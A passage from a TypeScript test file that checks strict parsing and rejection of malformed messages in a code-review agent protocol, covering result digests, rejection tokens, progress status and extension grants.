    const swapped = rejected(field === "baseSha" ? HEAD_REJECTED : BASE_REJECTED);
    expect(() => parseReviewAgentMessage({ ...message, result: swapped })).toThrow("digest mismatch");
    for (const invented of [INVALID_RESULT, "Review execution analysis_process_failed"]) {
      expect(() => parseReviewAgentMessage({ ...message, result: rejected(invented) })).toThrow("digest mismatch");
    }
  });
}

test("malformed final result text cannot invent a commit binding field", () => {
  for (const stdout of ["", "{", '{"headSha":', "[]", "null"]) {
    let error: unknown;
    try {
      parseNativeReviewAnalysis(stdout, BINDING_HEAD, BINDING_BASE);
    } catch (caught) {
      error = caught;
    }
    expect(error).toBeInstanceOf(ReviewResultError);
    if (!(error instanceof ReviewResultError)) throw new Error("Expected ReviewResultError");
    expect(["not_json", "not_object"]).toContain(error.code);
    expect(error.path).toBeUndefined();
    expect(error.repairable).toBeTrue();
    expect(reviewResultRejectionDiagnostic(error)).toBe(INVALID_RESULT);
    expect(parseReviewResultRejection(reviewResultRejectionDiagnostic(error))).toEqual({ rule: "invalid_result" });
  }
});

test("malformed commit binding paths cannot be promoted to a field cause", () => {
  for (const path of [
    undefined,
    "",
    "headSha.baseSha",
    "headSha ",
    "headSha\n",
    "summary",
    "findings[0].title",
    "schemaVersion",
  ] as const)
    expect(reviewResultRejectionDiagnostic(new ReviewResultError("commit_binding", path))).toBe(INVALID_RESULT);
  expect(reviewResultRejectionDiagnostic(new ReviewResultError("schema_version", "headSha"))).toBe(INVALID_RESULT);
  expect(reviewResultRejectionDiagnostic(new ReviewResultError("missing_field", "baseSha"))).toBe(INVALID_RESULT);
  expect(reviewResultRejectionDiagnostic(new ReviewResultError("commit_binding", "headSha"))).toBe(HEAD_REJECTED);
  expect(reviewResultRejectionDiagnostic(new ReviewResultError("commit_binding", "baseSha"))).toBe(BASE_REJECTED);
});

test("a valid v2 result with six axes and a merge-base attribution anchor parses after rejection", () => {
  const value = boundAnalysis();
  const parsed = parseNativeReviewAnalysis(JSON.stringify(value), BINDING_HEAD, BINDING_BASE);
  expect(parsed.schemaVersion).toBe(2);
  expect(parsed.headSha).toBe(BINDING_HEAD);
  expect(parsed.baseSha).toBe(BINDING_BASE);
  expect(Object.keys(parsed.axes).sort()).toEqual(["A1", "A2", "A3", "A4", "A5", "A6"]);
  expect(parsed.axes.A6.coverage).toBe("A6: product experience inspected.");
  expect(parsed.findings[0]).toMatchObject({
    blocking: false,
    evidence: { revision: "base", path: "src/binding.ts", startLine: 1, endLine: 1 },
    attribution: { anchors: [{ revision: "mergeBase", path: "src/binding.ts", startLine: 1, endLine: 1 }] },
  });
  expect(nativeAnalysisDigest(parsed)).toBe(
    nativeAnalysisDigest(parseNativeReviewAnalysis(JSON.stringify(value), BINDING_HEAD, BINDING_BASE)),
  );
  let legacyError: unknown;
  try {
    parseNativeReviewAnalysis(JSON.stringify({ ...value, schemaVersion: 1 }), BINDING_HEAD, BINDING_BASE);
  } catch (caught) {
    legacyError = caught;
  }
  expect(legacyError).toBeInstanceOf(ReviewResultError);
  if (!(legacyError instanceof ReviewResultError)) throw new Error("Expected ReviewResultError");
  expect(legacyError.code).toBe("schema_version");
  expect(legacyError.path).toBe("schemaVersion");
  expect(reviewResultRejectionDiagnostic(legacyError)).toBe(INVALID_RESULT);
});

const MALFORMED_REJECTIONS = [
  "result_rejected:",
  "result_rejected:v1",
  "result_rejected:v1:",
  "result_rejected:v1:commit_binding",
  "result_rejected:v1:commit_binding:",
  "result_rejected:v1:commit_binding:schemaVersion",
  "result_rejected:v1:commit_binding:summary",
  "result_rejected:v1:commit_binding:findings[0].title",
  "result_rejected:v1:commit_binding:BASESHA",
  "result_rejected:v1:commit_binding:baseSha:",
  "result_rejected:v1:commit_binding:baseSha:extra",
  `result_rejected:v1:commit_binding:baseSha:${"d".repeat(40)}`,
  "result_rejected:v1:commit_binding:baseSha ",
  "result_rejected:v1:commit_binding:baseSha\n",
  "result_rejected:v1:commit_binding:headSha,baseSha",
  "result_rejected:v1:invalid_result:",
  "result_rejected:v1:invalid_result:missing_field",
  "result_rejected:v1:invalid_result:summary",
  "result_rejected:v1:not_json",
  "result_rejected:v1:schema_version:schemaVersion",
  "result_rejected:v1:raw:Review result is not bound to the admitted commits",
  "result_rejected:v2:commit_binding:baseSha",
  "result_rejected:v2:invalid_result",
  "result_rejected:V1:invalid_result",
];

test("malformed reserved rejection tokens are refused at the shared parser, the result and the frame", () => {
  for (const diagnostic of MALFORMED_REJECTIONS) {
    expect({ diagnostic, parsed: parseReviewResultRejection(diagnostic) }).toEqual({ diagnostic, parsed: null });
    expect(() => parseReviewAgentResult(rejected(diagnostic))).toThrow();
    const result = rejected(diagnostic);
    const message = {
      version: 1,
      type: "result",
      attemptId: "claim-1",
      descriptorDigest: "d".repeat(64),
      agentIncarnation: "boot-1",
      result,
      resultDigest: unvalidatedDigest(result),
    };
    expect(() => parseReviewAgentMessage(message)).toThrow();
    expect(() => new ReviewAgentFrameDecoder().push(rawFrame(canonicalizeJson(message as never)))).toThrow();
  }
});

test("a valid rejection token is refused on any category except analysis_process_failed", () => {
  for (const diagnostic of [BASE_REJECTED, HEAD_REJECTED, INVALID_RESULT]) {
    for (const category of ["checkout_policy_blocked", "pr_checkout_rejected", "environment_fault"] as const) {
      expect(() => parseReviewAgentResult(rejected(diagnostic, category))).toThrow();
      const result = rejected(diagnostic, category);
      expect(() =>
        parseReviewAgentMessage({
          version: 1,
          type: "result",
          attemptId: "claim-1",
          descriptorDigest: "d".repeat(64),
          agentIncarnation: "boot-1",
          result,
          resultDigest: unvalidatedDigest(result),
        }),
      ).toThrow();
    }
    expect(() => parseReviewAgentResult({ ...result(), diagnostic })).toThrow();
  }
});

const PROGRESS_PHASES = [
  "unknown",
  "model_wait_or_stream",
  "tool_running",
  "awaiting_children",
  "retry_backoff",
  "validating_or_finalizing",
  "terminal",
] as const;

test("progress status messages bind the exact attempt identity and enforce closed flat status fields", () => {
  expect([...REVIEW_PROGRESS_VERDICTS]).toEqual(["running", "stale", "unknown", "terminal"]);
  expect([...REVIEW_PROGRESS_REASONS]).toEqual([
    "qualifying_progress",
    "no_qualifying_progress",
    "missing",
    "uncorrelatable",
    "producer_stale",
    "unreachable",
    "terminal_result",
  ]);
  const binding = {
    attemptId: "claim-1",
    descriptorDigest: "a".repeat(64),
    agentIncarnation: "boot-1",
    nonce: "nonce-1",
  };
  const request = { version: 1 as const, type: "status_request" as const, ...binding };
  expect(parseReviewAgentMessage(request)).toEqual(request);
  expect(new ReviewAgentFrameDecoder().push(encodeReviewAgentFrame(request))).toEqual([request]);
  const valid: ReviewProgressStatus = {
    verdict: "running",
    producerSeq: 7,
    milestoneSeq: 3,
    milestoneAgeMs: 1200,
    reason: "qualifying_progress",
    phase: "tool_running",
  };
  const response = { version: 1 as const, type: "status_response" as const, ...binding, ...valid };
  expect(parseReviewAgentMessage(response)).toEqual(response);
  expect(new ReviewAgentFrameDecoder().push(encodeReviewAgentFrame(response))).toEqual([response]);
  expect(parseReviewAgentMessage({ ...response, milestoneAgeMs: null })).toEqual({
    ...response,
    milestoneAgeMs: null,
  });
  for (const verdict of REVIEW_PROGRESS_VERDICTS)
    expect(parseReviewAgentMessage({ ...response, verdict })).toEqual({ ...response, verdict });
  for (const reason of REVIEW_PROGRESS_REASONS)
    expect(parseReviewAgentMessage({ ...response, reason })).toEqual({ ...response, reason });
  for (const phase of PROGRESS_PHASES)
    expect(parseReviewAgentMessage({ ...response, phase })).toEqual({ ...response, phase });
  for (const mutation of [
    { verdict: "progress" },
    { verdict: "RUNNING" },
    { reason: "stale" },
    { reason: "qualifying_progress " },
    { phase: "thinking" },
    { producerSeq: -1 },
    { producerSeq: 0.5 },
    { producerSeq: Number.MAX_SAFE_INTEGER + 1 },
    { milestoneSeq: -1 },
    { milestoneSeq: 1.5 },
    { milestoneAgeMs: -1 },
    { milestoneAgeMs: 1.5 },
    { milestoneAgeMs: "1200" },
    { nonce: "" },
    { nonce: "nonce 1" },
    { agentIncarnation: "" },
    { attemptId: "claim 1" },
    { descriptorDigest: "A".repeat(64) },
    { extra: true },
  ])
    expect(() => parseReviewAgentMessage({ ...response, ...mutation })).toThrow();
  expect(() => parseReviewAgentMessage({ ...response, version: 2 })).toThrow("version");
  const { verdict: _verdict, ...missingVerdict } = response;
  expect(() => parseReviewAgentMessage(missingVerdict)).toThrow("Missing or unknown protocol field");
  const { nonce: _nonce, ...missingNonce } = request;
  expect(() => parseReviewAgentMessage(missingNonce)).toThrow("Missing or unknown protocol field");
  expect(() => parseReviewAgentMessage({ ...request, producerSeq: 1 })).toThrow("Missing or unknown protocol field");
  expect(() => parseReviewAgentMessage({ ...request, nonce: "../bad" })).toThrow();
  expect(() => parseReviewAgentMessage({ ...request, agentIncarnation: "" })).toThrow();
});

test("extension grants and ACKs bind the full request identity and exact 30-minute grant fields", () => {
  expect(REVIEW_PROGRESS_EXTENSION_MS).toBe(1_800_000);
  const binding = {
    attemptId: "claim-1",
    descriptorDigest: "a".repeat(64),
    agentIncarnation: "boot-1",
    nonce: "nonce-1",
  };
  const fields = {
    producerSeq: 4,
    milestoneSeq: 2,
    grantId: "grant-1",
    extensionMs: REVIEW_PROGRESS_EXTENSION_MS,
  } as const;
  const grant = { version: 1 as const, type: "extension_grant" as const, ...binding, ...fields };
  const ack = { version: 1 as const, type: "extension_ack" as const, ...binding, ...fields };
  for (const message of [grant, ack]) {
    expect(parseReviewAgentMessage(message)).toEqual(message);
    expect(new ReviewAgentFrameDecoder().push(encodeReviewAgentFrame(message))).toEqual([message]);
    for (const mutation of [
      { extensionMs: 1_799_999 },
      { extensionMs: 1_800_001 },
      { extensionMs: "1800000" },
      { producerSeq: -1 },
      { producerSeq: 2.5 },
      { producerSeq: Number.MAX_SAFE_INTEGER + 1 },
      { milestoneSeq: -1 },
      { grantId: "" },
      { grantId: "grant 1" },
      { nonce: "" },
      { nonce: "nonce:with space" },
      { agentIncarnation: "" },
      { attemptId: "" },
      { descriptorDigest: "a".repeat(63) },
      { extra: true },
    ])
      expect(() => parseReviewAgentMessage({ ...message, ...mutation })).toThrow();
    const { extensionMs: _extensionMs, ...missingExtension } = message;
    expect(() => parseReviewAgentMessage(missingExtension)).toThrow("Missing or unknown protocol field");
    const { nonce: _nonce, ...missingNonce } = message;
    expect(() => parseReviewAgentMessage(missingNonce)).toThrow("Missing or unknown protocol field");
    expect(() => parseReviewAgentMessage({ ...message, version: 2 })).toThrow("version");
  }
});

test("inventory entries carry only an exact matching applied extension grant", () => {
  const attempt = { attemptId: "claim-1", descriptorDigest: "a".repeat(64) };
  const grant = {
    ...attempt,
    agentIncarnation: "boot-1",
    nonce: "nonce-1",
    producerSeq: 4,
    milestoneSeq: 2,
    grantId: "grant-1",
    extensionMs: REVIEW_PROGRESS_EXTENSION_MS,
  } as const;
  const entry = { ...attempt, state: "running", resultDigest: null, extensionGrant: grant } as const;
  const ack = { version: 1, type: "reconcile_ack", attempts: [entry] } as const;
  expect(parseReviewAgentMessage(ack)).toEqual(ack);
  expect(new ReviewAgentFrameDecoder().push(encodeReviewAgentFrame(ack))).toEqual([ack]);
  const bare = {
    version: 1,
    type: "reconcile_ack",
    attempts: [{ ...attempt, state: "running", resultDigest: null }],
  } as const;
  expect(parseReviewAgentMessage(bare)).toEqual(bare);
  for (const mutation of [
    { attemptId: "other" },
    { descriptorDigest: "b".repeat(64) },
    { agentIncarnation: "" },
    { nonce: "" },
    { producerSeq: -1 },
    { milestoneSeq: 1.5 },
    { grantId: "grant 1" },
    { extensionMs: 1_800_001 },
    { extensionMs: null },
    { version: 1 },
    { type: "extension_grant" },
    { extra: true },
  ])
    expect(() =>
      parseReviewAgentMessage({ ...ack, attempts: [{ ...entry, extensionGrant: { ...grant, ...mutation } }] }),
    ).toThrow();
  const { grantId: _grantId, ...missingGrantId } = grant;
  expect(() => parseReviewAgentMessage({ ...ack, attempts: [{ ...entry, extensionGrant: missingGrantId }] })).toThrow(
    "Missing or unknown protocol field",
  );
  expect(() => parseReviewAgentMessage({ version: 1, type: "reconcile", attempts: [attempt] })).not.toThrow();
  expect(() =>
    parseReviewAgentMessage({ version: 1, type: "reconcile", attempts: [{ ...attempt, extensionGrant: grant }] }),
  ).toThrow();
});

test("hello capabilities reject duplicates and malformed identifiers including the progress extension capability", () => {
  const hello = {
    version: 1 as const,
    type: "hello" as const,
    environmentId: "ssh-1",
    agentId: "agent-1",
    agentIncarnation: "boot-1",
    runtimeVersion: "0.5.7+linux",
    sdkVersion: "0.23.0",
    policyDigest: "d".repeat(64),
    presets: ["review-luna"],
    capabilities: ["ready", "review_progress_extension_v1"],
  };
  expect(parseReviewAgentMessage(hello)).toEqual(hello);
  expect(() =>
    parseReviewAgentMessage({
      ...hello,
      capabilities: ["review_progress_extension_v1", "review_progress_extension_v1"],
    }),
  ).toThrow("Duplicate");
  expect(() =>
    parseReviewAgentMessage({ ...hello, capabilities: ["review_progress_extension_v1", "bad capability"] }),
  ).toThrow();
});
